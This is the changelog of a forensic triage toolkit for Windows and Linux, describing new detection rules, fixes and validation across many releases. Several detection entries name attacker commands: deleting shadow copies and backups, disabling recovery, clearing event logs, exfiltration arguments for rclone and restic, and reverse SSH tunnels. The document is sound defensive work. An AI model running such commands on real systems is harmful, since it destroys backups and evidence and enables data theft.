# Changelog

All notable changes to TATAR Triage Toolkit are documented here.
The format follows [Keep a Changelog](https://keepachangelog.com/); versions use
[SemVer](https://semver.org/).

## [Unreleased]

## [1.24.2] — 2027-01-02

### Fixed
- **Windows: a reused process ID could pass for a parent.** Windows reuses PIDs, so a process that started after its "child" could be taken as that child's parent. The process tree now ignores such a parent, for the server-shell rule (`WIN-PROC-SERVER-SHELL`) and the Office or script host rule (`WIN-PROC-PARENT-CHILD`).
- **The server-shell rule raises at most 10 findings from the live process list** in both editions, as the 4688 pass already did. A build server (Jenkins or another Java CI) that starts shells all day no longer gives dozens of leads.
- Windows: `ConvertTo-EvtRecord` no longer names its parameter `$Event`, a PowerShell automatic variable (PSScriptAnalyzer `PSAvoidAssignmentToAutomaticVariable`).
- Linux: when `docker ps` does not answer, the note names both causes: the daemon is not running, or the user is neither root nor in the docker group.
- **Chain rules never raised an RMM tool that is present.** `WIN-RMM-PRESENT` is a usually-normal shape, and COR-04 to COR-06 skipped usually-normal leads, so ransomware preparation beside an installed AnyDesk stayed at Review. Such a lead is now raised like any other and leaves the usually-normal list, because a High is never usually normal.
- **Windows: an IOC hit stayed in the usually-normal list.** The IOC pass raised the finding to High but left its usually-normal flag set, so an RMM tool named by an indicator was printed under "usually normal". The Linux edition decides this from the severity and was not affected.
- **Linux: the virtualization field broke on bare metal.** `systemd-detect-virt` prints `none` and exits 1 there, so `none` and `unknown` were written on two lines in the summary and in `summary.json`.
- **Port 7777 is no longer a mining-pool port** in either edition: Unreal Engine, ARK and Terraria game servers use it, so a game PC connecting to a game server raised a mining lead.
- Linux: at most 20 notable shell-history lines per file are raised as findings (every line is still in the report); the timeline walk is bounded to 60 seconds; every `docker` and `podman` call has a time limit.

## [1.24.1] — 2027-01-02

### Fixed
- **Linux: one finding per kind of destination in a shell history.** 1.24.0 raised a finding for every mining pool, file-drop or tunnel name in a history file, so a history with many pool names gave as many leads. Now one finding per kind and file names up to five hosts, as the Windows edition groups its DNS cache.
- **The next step for an `eventlogs` finding said only "check whether the log was cleared"**, which is the wrong advice for a SQL Server brute force, DCSync or a password spray. It now says to read the events the finding names, check whether the account, address or change was expected, and whether a log was cleared; the playbook has steps for the domain and spray findings.
- **The next step for a `network` finding spoke only of hosts overrides**, which does not fit a mining pool, a file-drop site or a Tor client. It now also says to find the process behind an unexpected address or name.
- Docs: the exit code 3 with `-FailOn Correlated` in the README; the Linux README names all the Windows-only correlation rules (COR-01, COR-03 to COR-06); the container playbook says which running containers are judged.

## [1.24.0] — 2027-01-01

### Added
- **Destinations that mean something on their own (`WIN-NET-*`, `LNX-NET-*`, Review):** mining pools (T1496), the Telegram bot API and anonymous paste or file-drop sites (T1567), tunnel endpoints such as trycloudflare and ngrok (T1572), and Tor (T1090.003). Windows reads them from the DNS cache (as words, so a localized ipconfig reads the same); Linux from the shell history. Both editions also judge established connections to mining-pool ports and a Tor client listening on 9050 or 9150. One case table holds both editions to the same names.
- **WSL (`WIN-WSL-UNUSUAL-PATH`, Review):** the distributions registered for the user are listed with their folder and file system; one kept outside the user's own folders is a lead. WSL 1 shell histories are judged with the text rules. A WSL 2 `ext4.vhdx` is not opened, because that would start the distribution or mount a disk, and the run says so. Nothing starts wsl.exe.

### Fixed
- **Linux: `authorized_keys2` was not read.** OpenSSH's default `AuthorizedKeysFile` still honours it, so a key planted there (also by Redis) opened SSH unseen. Found by the Linux stand-in lab.

### Validation
- **Linux stand-in lab:** twenty-five stand-ins in a disposable container, 25 of 25 raised after the fix above. Destinations and WSL on an ordinary Windows desktop: nothing raised. See VALIDATION.

## [1.23.0] — 2026-12-31

### Added
- **Tunnels (`WIN-TEXT-TUNNEL`, `LNX-TEXT-TUNNEL`, Review):** cloudflared (also installed as a service), ngrok, `ssh -R` and `plink -R`, chisel, frp and a ligolo-style agent, in command lines, the shell or PowerShell history, 4104, 4688 and, on Windows, a service's binary path. One case table holds both editions to the same rules. T1572.
- **A web or database server starting a shell (`WIN-PROC-SERVER-SHELL`, `LNX-PROC-SERVER-SHELL`):** IIS (w3wp), SQL Server, Tomcat, Apache, nginx or PHP starting cmd, PowerShell, whoami, net and similar is High; java is Review, because build and CI hosts do it. Read from the running process tree and, on Windows, from 4688's parent field. On Linux a reconnaissance tool (id, whoami, nc) is High and a plain shell Review.
- **Failed SQL Server logons (`WIN-SQL-FAILED-LOGON`):** twenty or more 18456 events from one client; High from a public address. The Application log needs no administrator.
- **`-FailOn Correlated` / `--fail-on correlated`:** exit 3 only when an active High finding is backed by another (`relatedIds`), for a caller that pages someone and wants fewer, stronger alarms. `-FailOn High` is unchanged.

### Validation
- With these, the nine kinds of artifact the cross-check with The DFIR Report found missing are all covered. Windows Sandbox stand-ins W69 to W72 and the Linux detections suite: see VALIDATION.

## [1.22.0] — 2026-12-31

### Added
- **Linux: rclone and restic by their arguments (`LNX-TEXT-EXFIL-TOOL`, Review):** in running command lines and the shell history, also when the program was renamed (`copy SRC remote: --transfers`, `backup --files-from`, a repository on `s3:` or `b2:`). The same rules as the Windows edition; the shared case table now holds both editions to them.
- **Linux: attacker tools by file name (`LNX-FILE-DUALUSE-TOOL`, Review):** tunnels (chisel, frp, gost, ligolo), Kerbrute and NetExec, linPEAS and pspy, rclone and restic, XMRig, in `/tmp`, `/dev/shm`, `/var/tmp` and the users' Downloads and Desktop.
- **Linux: container escape paths:** a Docker, containerd or podman socket writable by every user (`LNX-CONTAINER-SOCK-OPEN`, High) or reachable from inside a container (`LNX-CONTAINER-SOCK-INSIDE`, High); a running container that is privileged, shares the host PID namespace, or mounts the host root or the Docker socket (`LNX-CONTAINER-ESCAPE-RISK`, High when the host root is mounted). Asking the daemon needs root or the docker group; without it the run says so.
- **Linux: a thread named like a kernel thread:** `/proc/PID/task/*/comm` is read too, so a program that names one thread `kworker/...` is caught as well as one that renames itself.

### Validation
- Linux detections: the three new checks run against a live sleeper with rclone arguments, a Python thread renamed `kworker/0:9` and a file named `chisel` in `/tmp`; all raised, and the control runs stayed quiet.

## [1.21.0] — 2026-12-31

### Added
- **Domain controller attacks, read from the Security and System logs (eventlogs):** Zerologon, a computer account changed by ANONYMOUS LOGON (`WIN-DC-ZEROLOGON`, High, 4742) and a burst of Netlogon failures (`WIN-DC-NETLOGON-FAIL`, Review, 5805); DCSync, replication rights used by an account that is not a domain controller (`WIN-DC-DCSYNC`, High, 4662; Entra Connect's MSOL_ account is left out); Kerberoasting, RC4 service tickets for user services (`WIN-DC-KERBEROAST`, 4769, High for three or more services from one account); AS-REP roasting (`WIN-DC-ASREP`, 4768).
- **Password spraying (`WIN-AUTH-SPRAY`, sessions, in -Quick):** one source failing against many accounts (4625, 4771, 4768 unknown name), or one account trying the credentials of many from this host (4648). High at ten accounts, Review at five.
- **Remote Desktop from the internet (`WIN-RDP-PUBLIC-LOGON`, sessions, in -Quick):** a 4624 type 10 logon from a public address; High when the same address also failed logons.
- **Chain rules COR-04 to COR-06:** an active High (ransomware preparation; credential theft; a cleared event log) raises the related Review findings on the same host one step to High, once, and says why in `confidenceReason`. `check_rule_ids.py` now fails when a chain names a ruleId that is not listed.
- The account checks read the Security log, which needs an administrator; run without one, they are reported as not checked rather than clean.

### Fixed
- Event queries filter on the event's own fields by XPath. FilterHashtable's named-data keys match nothing on Windows PowerShell 5.1, which the EVTX lab showed before release.

### Validation
- **Event log samples (1.21.0):** the hayabusa and EVTX-ATTACK-SAMPLES domain controller logs, run in Windows Sandbox: see VALIDATION.

## [1.20.0] — 2026-12-31

### Added
- **Ransomware preparation commands (`WIN-TEXT-RANSOM-PREP`, High):** shadow copies or backups deleted (`vssadmin delete shadows` or `resize shadowstorage`, `wmic shadowcopy delete`, removing `Win32_ShadowCopy`, `wbadmin delete catalog`), recovery turned off (`bcdedit ... recoveryenabled no`), event logs cleared (`wevtutil cl`, `Clear-EventLog`), in running command lines, the PowerShell history, 4104 and 4688. T1490, T1070.001.
- **Veeam and Active Directory credentials (credential dump, High):** Veeam's stored credentials read from its database or with `Veeam-Get-Creds` (T1555); the AD database copied with `ntdsutil` IFM or as `ntds.dit` from a shadow copy (T1003.003).
- **Exfiltration tools by their arguments (`WIN-TEXT-EXFIL-TOOL`, Review):** rclone and restic copying to remote storage, also when renamed (`winupdate.exe backup --files-from`, `sihosts.exe copy ... --transfers`). T1567.002.
- **Attacker-favoured tools by name (`WIN-FILE-DUALUSE-TOOL`, Review):** SoftPerfect NetScan (and its `netscan.xml`), Advanced IP Scanner, AdFind, SharpHound, rclone (and `rclone.conf`), restic and NetExec in Downloads, Desktop, Documents or a staging folder.
- **Staging folders (`WIN-FILE-STAGING`, Review):** programs and scripts in `C:\PerfLogs`, `C:\Intel`, `C:\temp`, `C:\Users\Public` and the root of ProgramData, one finding per folder. T1074.001.
- **Remote-access tools:** SimpleHelp, RustDesk and GoTo Resolve in the RMM catalogue; AnyDesk's `ad_svc.trace` read for the address each session came from.
- The viewer's attack path gains Discovery, Collection and Exfiltration columns.
- **Verdict line.** Every run ends with one line, on the console and under the summary.txt header: *LOOK FURTHER* with the number of active High findings, or *no High finding*, which for `-Quick` says how many modules ran and that it is not a clean bill of health. Word for word the same in both editions, from shared test cases (`tests/fixtures/run-verdict-cases.tsv`).
- **`allowlist.sample.json` shows `rules[]`.**

### Fixed
- **Windows: an LSASS dump written with cmd.exe carets (`#+0000^24`) passed the credential-dump rules.** They now read the text as cmd.exe runs it. Found by the cross-check with The DFIR Report.

### Validation
- **Event logs, second round:** EVTX-ATTACK-SAMPLES (32 of 86 files raise a finding, 28 at 1.17.9), hayabusa-sample-evtx, and the clean Windows 11 and Server 2022 DC logs of evtx-baseline (no High), all run inside Windows Sandbox.
- **The DFIR Report:** 11 case reports set against what Tatar raises. The five kinds of artifact missed most often became the rules above; the other four (domain controller events, RDP from a public address, tunnels, a server starting a shell) are listed in VALIDATION.
- **Detection round (1.20.0):** eight new Sandbox stand-ins (W61–W68) all raised a finding; the earlier stand-ins gave the same result; a clean Sandbox and the clean Windows 11 and Server 2022 DC logs raised nothing from the new rules.

## [1.19.0] — 2026-12-31

Stable rule ids, a precision gate measured on clean hosts, and a collector that no longer floods the PowerShell log it reads. Schema 1.11 only adds a field.

### Fixed
- **Windows: a run no longer pushes script-block evidence out of the PowerShell log.** `Get-NetTCPConnection`, `Get-NetFirewallRule`, `Get-NetFirewallProfile`, `Get-ScheduledTask`, `Get-SmbShare`, `Get-SmbMapping`, `Get-SmbSession`, `Get-Volume`, `Get-Disk`, `Get-MpComputerStatus` and `Get-MpPreference` are CDXML modules, and importing one makes PowerShell write every function it generates to `Microsoft-Windows-PowerShell/Operational` as event 4104. Measured on Windows 11: one `-All` run wrote 404 events (about 5.6 MB) into the default 15 MB circular log, so the script-block history an investigator needs, including events 4104 that Tatar itself reads, was overwritten. The same classes are now read with `Get-CimInstance` and their enum values mapped to the names the cmdlets printed: 41 events per run (Tatar.ps1's own text, which PowerShell logs on its own), and the report reads as before. A full run on the same desktop also went from 104 to 38 seconds.
- **Unreadable folders are named, up to three.** Both editions named only the first folder a walk could not open; they now name up to three, so one stray folder reads differently from a whole profile. The Mark-of-the-Web walk, which still skipped unreadable folders in silence, counts and names them like the other walks.

### Added
- **AV-10 (docs/AV-SAFETY.md): no CDXML module is imported.** `check_av_safety.py` fails the build on an `Import-Module` or a CDXML cmdlet in the collector.
- **Precision gate (`.github/scripts/check_precision.py`, in CI):** compares a run on a known-clean host with `tests/fixtures/precision-baseline.json`, per ruleId. A High the baseline does not allow, a rule the baseline does not list, or a rule over its ceiling fails and is named. Recorded: Windows Sandbox (4 findings, no High), an Ubuntu VM (none) and the two GitHub runners, whose image-made Highs (test signing, cleared logs) are allowed on that host only. CI runs it on both runners at every push. The baseline stores ruleIds and counts only.
- **`ruleId` on every finding (schema 1.11).** A stable id of the check that raised the finding, independent of its wording: `WIN-PROC-PARENT-CHILD`, `LNX-PROC-MEMFD`, `WIN-TEXT-STAGER`. Text-indicator findings take their id from the indicator kind, not from where the text was read. The field is optional in the schema, so 1.10 output still validates and a 1.10 reader ignores it.
- **`schema/rules.json`:** every ruleId either collector can emit (75 Windows, 43 Linux) with its edition, category, usual severity and a short title.
- **`.github/scripts/check_rule_ids.py`** (in CI): every `Add-Finding` / `add_finding` call passes a ruleId, and the collectors and `schema/rules.json` list the same ids, both ways.
- **Allowlist `rules[]`:** ruleIds whose findings are all known-good on an estate. Checked after paths, publishers and hashes; the reason names the rule (`allowlist rule: <id>`), and an IOC hit still re-activates the finding.
- **`tatar-diff.py`** shows the ruleId on each line and adds `byRule` (new and resolved per ruleId) to `--json`; **`tatar-siem.py`** writes it as ECS `rule.id` and `tatar.ruleId`; **the viewer** shows it in a finding's details and searches it.

### Changed
- A full `-All` run on a CI runner is part of the Windows job, for the precision gate.
- A finding without a well-formed ruleId is refused and counted as an error, like an unknown severity.
- Both contract harnesses assert that every finding carries a ruleId listed for its edition.

## [1.18.1] — 2026-12-29

Three corrections to 1.18.0 from an outside review, no new detection.

### Fixed
- **Linux: a process run from a memory file under a container runtime is Review, not High.** Only runc's own copy was recognised; a memory-file process whose parent is a container runtime or its shim (containerd-shim, conmon, crun, runc, youki, runsc, podman, dockerd, containerd, CRI-O) is now most likely the moment the runtime starts a container. The High finding also says that only `--dump-deleted` keeps a copy.
- **Linux: the kernel-thread name check maps to T1036.005, not T1036.004.** T1036.004 is about the names of tasks and services; MITRE lists a process renamed `[kworker:0/1]` under T1036.005 (Match Legitimate Resource Name or Location).
- **LOLDrivers feeds on machines with hardware utilities.** Fan, RGB and overclocking utilities ship listed vulnerable drivers (MSI Afterburner's RTCore64.sys, Gigabyte's gdrv.sys, ASUS's AsIO.sys), and every feed match is High. TOOLS, IOC-FEEDS (EN/MN) and the comment the tool writes into the feed now say to start with `--category malicious` on such machines.

### Tests
- **`tests/test-linux-detections.sh`:** six cases for the container-runtime parent (containerd-shim, conmon, crun excused; bash, systemd and an unreadable parent not).

## [1.18.0] — 2026-12-28

New detections on what the collectors already read, and a tool for a known-vulnerable driver list. No new collection, no new module, no schema change.

### Added
- **PowerShell stager (Windows).** A script decoded from base64, decompressed with Gzip or Deflate and run with `Invoke-Expression` or `[scriptblock]::Create` in one piece is High (T1059.001, T1027, T1140), in a 4104 script block, a command line, the PowerShell history or event 4688. All three have to be there; a long base64 run counts as one word, and text longer than 4000 characters after that is skipped, so a large module that names the three words is not flagged. The collector decodes nothing: a `-EncodedCommand` is read in the 4104 PowerShell writes for it.
- **LSASS dump through MiniDumpWriteDump or Out-Minidump (Windows),** next to the comsvcs and ProcDump rules (T1003.001).
- **Browser password exporters.** HackBrowserData (both editions), SharpChrome, and WebBrowserPassView with a silent export switch (Windows) in the same places, High, T1555.003. WebBrowserPassView opened without one is a person looking at their own passwords and raises nothing.
- **Linux: four checks.** A program carrying a kernel thread's name (`kworker/…` and others) whose parent is not kthreadd, High (T1036.004); a process run from a memory file (`/memfd:`), High (T1620), runc's own copy Review; an `authorized_keys` or cron file that starts with a Redis database header, High (T1098.004, T1053.003); an XDG autostart entry that starts a program from a temporary or hidden directory or hands a download or decode to a shell, Review (T1547.013). All four read what any user can read, except other users' process images and home folders, as before.
- **`tools/tatar-loldrivers.py`.** Turns the LOLDrivers catalogue you downloaded into an IOC feed: SHA-256 only (the catalogue says its names are for hunting, not matching), with the newest entry and the catalogue's own hash in the feed's comment. Measured on the December 2026 catalogue: 2,237 hashes from 660 drivers; a run with that feed took 13 seconds on a workstation.

### Changed
- **The viewer's attack path** has T1555 in the Credential access column; `check_viewer.py` failed until it did, which is what the gate is for.
- **Documentation (EN/MN):** MITRE_ATTACK, THREATS, AV-SAFETY, TOOLS, IOC-FEEDS and README describe the new rules and the tool; AFTER-COLLECTION names example tools for the next step (a scanner for injected code, an unpacker in a virtual machine, an isolated ELF toolkit), each with its cost.

### Tests
- **Shared text-indicator cases:** 16 new rows (stagers, MiniDumpWriteDump, Out-Minidump, the three exporters, and the look-alikes that must stay quiet); the Windows test also checks the ATT&CK technique each message maps to.
- **`tests/test-linux-detections.sh`:** 25 new checks, among them a real run that starts a program renamed `kworker/u8:1` and one run from a memory file, and an XDG entry that is found and then gone; the Redis-header cron case runs in the disposable-root part.
- **`tests/test-loldrivers.py`** (21 checks, in CI): hostile values, duplicates, category filter, merge, exit codes, the same output for the same input.
- **Lab:** four new Windows Sandbox stand-ins (W57 to W60), three found as High and the negative control quiet; on a workstation, not elevated, with Defender on, no new finding and no Defender event ([VALIDATION](docs/VALIDATION.md#detection-round-1180)).

## [1.17.14] — 2026-12-27

Viewer fixes from a review of 1.17.13, no new detection.

### Fixed
- **Viewer: one control for suppressed findings.** The *show suppressed* box and the **Show** filter contradicted each other (with *need attention* chosen, the box let suppressed findings past one test and the next one dropped them), and a card press cleared the box without saying so. The box is gone; **Show** now also offers *everything*, the default stays *all but suppressed*.
- **Viewer: a comparison loaded after opening a node showed only that node.** Loading an earlier scan now clears the opened finding, so the whole list comes back with its *new* and *changed* marks.
- **AV-SAFETY: the Монгол link skipped the Mongolian introduction.** It pointed at the claims table; it now opens the Mongolian half from its first line, and README.mn links there too.

### Tests
- **`tests/test-viewer.py`:** a comparison after a node lists every finding again, and Show is the only control for suppressed findings.

## [1.17.13] — 2026-12-27

Viewer fixes, no new detection. A review of 1.17.12 found that the attack-path lines were never shown and that a node could open the wrong finding; both are fixed and now tested, with a gate that keeps the viewer's module groups and ATT&CK columns in step with the collectors.

### Fixed
- **Viewer: the attack-path lines were hidden.** A stray brace in the style sheet left `canvas.links{display:none}` outside its narrow-screen block, so the lines between linked findings were drawn but never visible. Unused rules from an earlier layout were removed with it.
- **Viewer: a node, a Start with entry or a related id could open the wrong finding.** They searched for the id, so TTR-F-12 also matched TTR-F-120, and for a usually-normal or suppressed finding the first element of the list was a divider. They now open the finding with that exact id; changing any filter shows the whole list again.
- **Viewer: the attack path used a tactic ATT&CK no longer has.** "Defense evasion" is now "Stealth / Defense impairment", as in ATT&CK v20.1 and `docs/MITRE_ATTACK.md`, so log clearing (T1685.005) sits under the right heading.
- **Viewer: cards and tags now filter exactly what they count.** A new **Show** filter (need attention, usually normal, suppressed) is set by the Need attention, High, Review, Usually normal and Suppressed cards, the tags and the module bars; Correlated and IOC tags set the Confidence filter. Before, Usually normal, Correlated and IOC did nothing and Suppressed added the suppressed findings to all the others.
- **Viewer: Start with is the first thing in the summary** again, above the counters, as the 1.17.9 "first screen" intended.
- **Viewer: more than 60 strong leads** are no longer cut silently: the panel says how many were not placed.
- **Viewer: four smaller faults found while reading it line by line.** The Change filter showed before any comparison (an ID rule overrode `.hidden`); the coverage table took the card-grid style; a file without `privileged` was called a standard-user run; a file dropped outside the drop zone replaced the page.

### Tests
- **`check_viewer.py`:** every module of both collectors must sit in one overview group and every technique they emit in one attack-path column, and no column may be called Defense evasion. Each rule was proven by breaking it.
- **`tests/test-viewer.py`:** eleven new checks, among them that the line canvas is visible and has ink, that a node opens TTR-F-12 and not TTR-F-120, that a related usually-normal id opens its card and not the divider, and that each card shows exactly what it counts.
- **`tests/test-viewer.py` waits for each file's own "Loaded" message** before checking it. It used to wait for any finding card, which could still be the previous file's, and one check failed in CI on that race; waits are polled from the test, because the page's policy rightly refuses the string evaluation Playwright's own wait uses.

### Documentation
- **ANALYSIS (EN/MN)** describes the Show filter, the Start with position, the tactic names and the new gate.
- **What Windows does on its own (README, AV-SAFETY, SECURITY-TESTING; EN/MN).** While this release was tested, the containment check (W8) saw port-80 connections to Microsoft and Akamai addresses on a CI runner once, and a rerun was clean. The collector opens no connection; Windows' certificate code may fetch a revocation list or a root update when a signature is checked with a cold cache. That is now said where the offline claim is made.
- **Mongolian review:** "итгэлцэл" (trust) was corrected to confidence in ANALYSIS.mn; the imperative is plain throughout (nine "-аарай/-ээрэй" forms); case endings after English words made uniform ("finding-ууд", "run-ы").

## [1.17.12] — 2026-12-27

Viewer and documentation only, no new detection: an at-a-glance view and a possible attack path in the viewer, its comparison fixed and tested in CI, and the Mongolian pages completed and reviewed.

### Added
- **Viewer: an at-a-glance view and a possible attack path.** Above the run details the viewer now shows counter cards (need attention, High, Review, usually normal, suppressed, modules that hit a limit), a three-step view (what was looked at, where the findings came from, what needs you), a severity ring and the findings that need attention by module; cards, tags and bars filter the list. A new panel places the strongest leads (High, IOC, correlated) in ATT&CK tactic order and joins the ones a correlation rule linked; it is labelled as inferred and not proven, and opens each finding in the list. Same single file, no network access, the policy hash resealed; `check_viewer` and `test-viewer` pass.

### Changed
- **Viewer search** also covers the recommendation, ATT&CK techniques, the IOC indicator, the evidence file and section, and the fingerprint. The attack-path note says that its columns follow the ATT&CK matrix, not the clock. Keyboard focus moves to the list after a card or tag filters it, and the step arrows are hidden from screen readers.

### Tests
- **`tests/test-viewer.py` runs in CI** (Docs parity job, Playwright pinned). Seven new checks: the counter cards and three-step view, the attack path and its label, a card filtering the list, search over the recommendation, comparison with an earlier scan of the old schema, and a run with no findings.

### Fixed
- **Viewer: "Compare with an earlier scan" showed its result out of sight.** The comparison panel sat below the run summary and the only sign of success was a short line by the button, so it looked as if nothing had happened. The page now scrolls to the comparison, the message gives the counts (new, changed, unchanged, gone), the button says which file to pick (the `summary.json` or `findings.json` of an earlier run on the same host), the page header explains the two steps, and picking the same scan twice is called out.

### Documentation
- **Comparison, coverage, security testing and validation in Mongolian.** Each has a `.mn.md` twin held to an exact mirror by `check_readme_parity.py --pairs`; the Mongolian pages now link to each other instead of to the English ones. RI-05 also checks the results heading of `SECURITY-TESTING.mn.md`, with a mutation in `tests/test-release-integrity.py`.
- **Mongolian language review.** README.mn, linux/README.mn and every `docs/*.mn.md` were read for grammar, spelling and wording: broken sentences rewritten, calques replaced, one term per concept and one form of address throughout. The README states the question the tool answers and notes that its screenshots are English because the tool's output is.
- **README: the note on Mongolian coverage was out of date.** It still listed eight documents as English only; every operator-facing page is now in both languages.
- **AV-SAFETY: the Mongolian half reviewed** with the same grammar and wording rules as the `.mn.md` pages.
- **THREATS and VALIDATION tidied (both languages).** THREATS says plainly that Active Directory itself is not examined; VALIDATION's closing note names the next host worth measuring: one that was really intruded.

## [1.17.11] — 2026-12-23

Assurance only, no new detection: standards alignment, release provenance and an OpenSSF Best Practices passing badge.

### Changed
- **Workflow permissions are read-only at the top.** `release.yml` and `metrics.yml` gave the whole workflow `contents: write`; the write permissions now belong to the one job that needs them.
- **Each release carries its provenance bundle** as `tatar-triage.intoto.jsonl`, the same signed statement `gh attestation verify` checks, so a download can be verified offline (`--bundle`).

### Documentation
- **OpenSSF Best Practices: passing** (project 18621, all 67 criteria of the metal series met), with its badge on the README.
- **README: the comparison table moved to `docs/COMPARISON.md`** ("At a glance"); the README keeps a short paragraph on how Tatar Triage fits beside collectors, fleet platforms and event-log hunters.
- **Standards alignment (`docs/STANDARDS-ALIGNMENT.md`, English and Mongolian).** One page, standard by standard, with what the tool does, what it does not do, the evidence and a status: SSDF, OWASP Top 10:2025, ASVS 5.0, OWASP CI/CD, OpenSSF Scorecard, ISO/IEC 27001, NIST SP 800-86, ISO/IEC 27037, RFC 3227, ISO/IEC 27041, 27042 and 27043, NIST SP 800-61 Rev. 3, ISO/IEC 27035, CIS Controls v8.1, PCI DSS and selected NIST SP 800-53 controls. The author's own mapping, not a certification.
- **OWASP ASVS 5.0.0 (`docs/SECURITY-TESTING.md`).** The ASVS table moved from 4.0 to the 5.0.0 numbering, compared with the 5.0.0 text; a property no ASVS item fits says so.
- **Payment card data (`docs/PRIVACY.md`).** The tool processes none, but the evidence folder can still hold card numbers; where PCI DSS applies, protect it as cardholder data.
- **Recorded test results are from the 1.17.10 CI run (`docs/SECURITY-TESTING.md`)**, and the EVTX-ATTACK-SAMPLES round names the collection's commit and the zip's SHA-256, so it can be repeated (`docs/VALIDATION.md`).
- **The sample summary and viewer images come from a 1.17.10 lab run.** Re-run in the Windows Sandbox with the 56 stand-ins: the same results as 1.17.9, no regression.

## [1.17.10] — 2026-12-22

Hardening only, no new detection: the last release before a feature freeze.

### Fixed
- **TATAR_TEST_BIN is taken only from a directory the running account owns and no one else can write to (Linux).** The test suite's override put its directory first in the search path whatever it was; a world-writable or relative one is now ignored, and either way the run says so in `tatar.log` and under WHAT COULD NOT BE CHECKED. `tests/run-tests.sh` T12 (+3).
- **packageOwned is off unless the allowlist sets it (Linux).** An allowlist without the key used to trust every binary a dpkg/rpm package owns, but ownership says where a file came from, not that it is unchanged: a replaced package binary was suppressed too. A missing key, or a file that cannot be parsed, now suppresses nothing on that ground, and `allowlist.sample.json` ships it `false`.
- **No ip, route or arp left the routes and neighbours empty (Linux).** The same minimal hosts that have no ss now get the routing table from `/proc/net/route` (`proc_route_decode`, pure awk: interface, destination/prefix, gateway) and the neighbours from `/proc/net/arp`. `tests/test-proc-net.sh` (+3).
- **The Linux collector searches the system directories first.** Run as root with the caller's PATH, a planted `ss`, `ps` or `sha256sum` early in that PATH (or in `.`) would have run instead of the real one. PATH is now `/usr/sbin:/usr/bin:/sbin:/bin`, then the local and snap directories; the caller's PATH is recorded in `chain_of_custody.txt`. `tests/run-tests.sh` T11 (+2).
- **Windows runs system programs from the system directory.** `net.exe`, `reg.exe`, `wevtutil.exe` and the rest were started by bare name, which Windows also looks up in the current folder and along PATH. A bare name that exists in the system directory now runs from there (`Resolve-SystemTool`). `tests/Test-StaticReviewFixes.ps1` (+7).
- **winpmem.exe and autoruns64.exe are recorded before they run (Windows).** Their SHA-256 and Authenticode status go into the report and `chain_of_custody.txt` (`Tools run`), and a copy that is not validly signed is named under WHAT COULD NOT BE CHECKED. It still runs: the examiner put it there.
- **The collectors are plain ASCII, and a gate keeps them so (RI-12).** One comment in `Tatar.ps1` held Cyrillic. Windows PowerShell 5.1 reads a script without a BOM in the machine's code page, so a signed script could have failed to verify on a machine with another one.
- **The Windows report pointed at a file that is not part of the repository.** The note under the HKCU Run keys now says what to do instead: `-CollectHives` copies each profile's NTUSER.DAT where it is not locked.

### Documentation
- **The self check is named for what it is (`docs/USAGE.md`).** An integrity check, not a signature: whoever can replace the script can replace `SHA256SUMS.txt` beside it; the release itself is verified with `gh attestation verify`.
- **Exit code 3 and step errors (`docs/USAGE.md`).** A `3` does not say whether a step also failed; the `Errors` line and `errorsLogged` are written either way.
- **Validation at a glance (README)** gains the EVTX-ATTACK-SAMPLES row and the 1.17.9 Sandbox re-run.
- **What the event-log rules cannot see, and what grouping does not hide (`docs/ANALYSIS.md`).** The rules read the newest records, so a log flooded after the fact pushes older events out of reach; grouping is presentation only and `findings.json` keeps every finding.

## [1.17.9] — 2026-12-20

### Changed
- **Viewer: the leads to read first are on the first screen (`tools/viewer.html`).** **Start with** now sits right under the run facts and names each of up to three leads with its message, before the coverage table; a limitation list longer than five lines is folded behind "show all". `tests/test-viewer.py` (+2).

### Fixed
- **A service installed as a bare `cmd.exe` was not raised (Windows).** Found by running the event rules against EVTX-ATTACK-SAMPLES: a named-pipe escalation installed two services whose image path was just `cmd.exe`. The shell rule matched `cmd /c` but not cmd alone; cmd is never a service binary. `tests/Test-ClickFix.ps1` (+6).
- **PowerShell script blocks were not read for the text indicators (Windows).** A credential dump, a URL written in hex or base64 and a URL to a bare public IP were looked for in command lines, shell history and 4688, not in 4104. They are now.
- **Event 7045 is read only from the Service Control Manager (Windows).** The same rule as 104 and 1102: another provider can reuse the number, and only the Service Control Manager's 7045 means a service was installed.

### Fixed (reliability)
- **Constrained Language Mode is named and the run stops (Windows).** Under an AppLocker or WDAC policy PowerShell runs scripts in ConstrainedLanguage mode, which blocks the .NET calls the collector uses; it would have failed module by module into a folder that looked thin but clean. It now stops before writing anything, exits 1 and says why. `tests/Test-LanguageMode.ps1` (4).
- **No ss, netstat or lsof left the socket table empty (Linux).** A minimal container, a BusyBox or a hardened host often has none of them. The table is now read from `/proc/net/{tcp,tcp6,udp,udp6}` (`proc_net_decode`, pure awk), with the owning process from `/proc/<pid>/fd` where this account can see it, and `external_ips.txt` is written from it; a note says so. `tests/test-proc-net.sh` (7).
- **tatar.log and the report's NOTE and ERROR lines were local time with no zone (both editions).** They are now UTC with a `Z`, like the findings and the summary, so they line up in a timeline.
- **The allowlist hash match read the hash as a pattern (Linux).** `grep -qix` is now `grep -qixF`, like the IOC match. A SHA-256 has no pattern characters, so no result changes.

### Fixed (from two more machines in ordinary use)
- **The per-user COM check took minutes on a profile with thousands of CLSIDs (Windows).** HKCU was walked with Get-ChildItem, Test-Path and Get-ItemProperty per key, about 0.1 s a CLSID: 4,208 per-user CLSIDs held `persistence` for over two minutes. HKCU is now read through .NET like HKLM already was. Lab stand-in W54: 3,000 per-user CLSIDs.
- **One program taking over another product's COM classes raised one High per class (Windows).** An office suite registered its own `wps.exe` per user for 23 Word, Excel and PowerPoint CLSIDs: 23 Highs buried the rest of the report. Hijacks naming the same per-user server are now one finding with the count and the first CLSIDs (`Group-ComHijack`); a single hijack reads as before. Severity is unchanged. Lab stand-in W55.
- **A file share typed into Win+R was a finding (Windows).** `\\fileserver` and `\\10.0.0.20\Public` are office work; 14 of them were 14 Reviews. A plain share or folder (`Test-RunMruPlainShare`) is still listed in the report and no longer raised; a WebDAV path (`@SSL`, `@port`) or a program or script on a share still is. Lab stand-in W56.
- **A paused console looked like a slow module (Windows).** A selection in the console window (QuickEdit) blocks every write until Enter or Esc; tatar.log showed 465 s between a module's START and OK lines while the module took 127.8 s. A console write that blocks for more than 5 s is now logged as such.

### Fixed (from a machine in ordinary use)
- **Event 104 from another provider was read as "a log was cleared" (Windows).** Other providers reuse the number: a smartcard reader's 104 in the System log raised a High "Event log cleared" with "Logs cleared: 7". Events 104 and 1102 are now read only from `Microsoft-Windows-Eventlog`, the event log service that writes them when a log is cleared.
